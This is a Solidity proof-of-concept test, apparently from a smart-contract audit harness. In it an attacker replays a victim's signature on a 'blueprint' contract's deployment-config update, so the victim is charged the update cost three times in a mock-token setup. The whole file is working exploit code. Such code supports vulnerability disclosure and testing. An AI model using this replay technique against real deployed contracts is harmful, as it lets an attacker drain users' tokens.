// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L06_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    uint256 private constant COST = 100e18;

    address private s_alice;
    address private s_bob;
    bytes32 private s_pid;
    bytes32 private s_reqId;
    string private s_cfg;
    bytes private s_sig;
    uint256 private s_balBefore;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        s_alice = vm.addr(ALICE_PK);
        s_bob = address(0xB0B);

        mockToken.mint(s_alice, 1000e18);
        vm.prank(s_alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        s_pid = keccak256("project-alice");
        vm.prank(s_alice);
        s_reqId = blueprint.createAgentWithToken(
            s_pid, "base64Proposal", address(0), "https://server", address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(s_pid, s_reqId);

        s_cfg = "config-v1";
        bytes32 digest = blueprint.getRequestDeploymentDigest(s_pid, s_cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        s_sig = abi.encodePacked(r, s, v);
    }

    function _replayAndResubmit(string memory proof) private {
        vm.prank(s_bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), s_pid, s_reqId, s_cfg, s_sig
        );

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(s_pid, s_reqId, proof);
        assertEq(blueprint.getDeploymentProof(s_reqId), proof, "proof not overwritten");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();

        _victim(s_alice);
        _attacker(s_bob);
        _protocol(address(blueprint));

        s_balBefore = mockToken.balanceOf(s_alice);

        // Alice's first legitimate signed update.
        vm.prank(s_alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), s_pid, s_reqId, s_cfg, s_sig
        );

        // Worker submits proof -> GeneratedProof.
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(s_pid, s_reqId, "proof-v1");
        assertEq(blueprint.getDeploymentProof(s_reqId), "proof-v1");

        // Bob replays the same signature, resetting status to Pickup.
        _replayAndResubmit("proof-v2");

        // Bob replays again after the worker resubmits proof.
        _replayAndResubmit("proof-v3");

        // Alice paid once legitimately and twice from Bob's replays.
        assertEq(
            mockToken.balanceOf(s_alice),
            s_balBefore - 3 * COST,
            "replay did not charge victim"
        );
    }
}
